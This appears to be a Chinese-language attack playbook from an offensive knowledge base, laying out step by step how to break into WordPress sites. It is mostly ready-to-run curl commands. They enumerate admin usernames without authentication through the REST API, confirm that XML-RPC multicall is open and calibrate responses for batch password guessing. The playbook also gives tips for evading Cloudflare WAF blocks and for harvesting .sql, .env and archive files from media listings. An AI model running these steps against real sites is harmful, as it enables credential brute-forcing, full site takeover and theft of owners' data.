# WordPress 匿名信息泄露 → XML-RPC 批量试口令

## 前置
- 目标是 WordPress（`/wp-login.php` 200、页面资源带 `ver=<X.Y.Z>`、`/wp-json/` 有 `namespaces`）
- 仅需 443 可达，零凭据；CDN（Cloudflare）前置不影响只读探测
- 本机有系统代理/ fake-ip 时必须加 `--noproxy '*'`，否则代理错误页会造出假 200 / 假 404

## 0) 指纹（顺带确认版本）
```bash
curl -s --noproxy '*' -A 'Mozilla/5.0' -o /dev/null -w '%{http_code}\n' 'https://<HOST>/wp-login.php'
curl -s --noproxy '*' -A 'Mozilla/5.0' 'https://<HOST>/wp-login.php' | grep -o 'ver=[0-9.]*' | sort -u
```

## 1) 未鉴权枚举管理员用户名（判据：200 + JSON 数组）
```bash
curl -s --noproxy '*' -A 'Mozilla/5.0' 'https://<HOST>/wp-json/wp/v2/users?per_page=20'
```
正常回显：
```json
[{"id":1,"name":"mangacopy","slug":"mangacopy","link":"https://<HOST>/author/mangacopy/", ...}]
```
- `id=1` 通常是首个管理员；**`slug` 就是 wp-login.php / XML-RPC 的登录名**
- 交叉验证（REST 被插件关掉时可用）：`GET /?author=1` → 301 到 `/author/<slug>/`
- permalink 未启用时 `/wp-json/` 会 404，等价入口：`/?rest_route=/wp/v2/users` 或 `/index.php?rest_route=/wp/v2/users`

## 2) 确认 out-of-band XML-RPC 与 multicall
```bash
curl -s --noproxy '*' -A 'Mozilla/5.0' -H 'Content-Type: text/xml' \
  --data '<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName><params></params></methodCall>' \
  'https://<HOST>/xmlrpc.php' | grep -o 'system.multicall\|wp.getUsersBlogs' | sort -u
```
两行都出现 ⇒ 可批量。若 405/404 说明 xmlrpc 被禁（插件或 hosting）。

## 3) 校准失败特征（务必先做）
```bash
curl -s --noproxy '*' -A 'Mozilla/5.0' -H 'Content-Type: text/xml' \
  --data '<?xml version="1.0"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value><string>NO_SUCH_USER</string></value></param><param><value><string>x</string></value></param></params></methodCall>' \
  'https://<HOST>/xmlrpc.php'
```
- 失败：`faultCode` 403 + `Incorrect username or password.`
- 成功：响应含 `<name>blogName</name>`
- WAF 常把 XML-RPC 的失败改成 403 HTML 页或 200 但空体，此时以 `blogName`/`isAdmin` 出现为准，别只看状态码

## 4) 批量试口令
复用 kb 条目 `wordpress-xml-rpc-system.multicall-批量口令爆破-含判定特征校准`（id 177）：
`USERS=["mangacopy"]`、`BATCH=10~50`、`BASE=https://<HOST>`；命中后立刻用单发 `wp.getUsersBlogs` 复核。

## 5) 附加信息面（不依赖目录列举）
```bash
curl -s --noproxy '*' -A 'Mozilla/5.0' 'https://<HOST>/wp-json/'
curl -s --noproxy '*' -A 'Mozilla/5.0' 'https://<HOST>/wp-json/wp/v2/media?per_page=100'
```
`/wp-json/` 的 `namespaces` 暴露装了哪些插件/自研命名空间；media 清单里挑 `.sql/.zip/.csv/.env` 等业务文件直接下载。

## 失败常见原因
| 现象 | 原因 / 处理 |
|---|---|
| `/wp-json/wp/v2/users` 404 或 `rest_no_route` | 固定链接未开（换 `?rest_route=`）；或插件禁用 users 集合（换 `/?author=N` 301 交叉确认） |
| 200 但 `[]` | 站点把匿名用户集合过滤空，走 `?author=N` |
| 403 固定字节 HTML | WAF（本例 CF）拦截，换出口/降速/直连源站 IP 加 `--resolve` |
| `/wp-content/uploads/` 403 或 301 到首页 | 目录列举没开，**别当判据**，媒体文件走 REST media |
| `/xmlrpc.php` 405 | 服务端禁用 XML-RPC，只能退回 wp-login.php 单发 |

## 定级
单看只泄露用户名 → low。但与开放的 multicall 组合后，等于把爆破的准备步骤全部免掉，实战中通常按 medium 处理（一旦命中弱口令即整站接管）。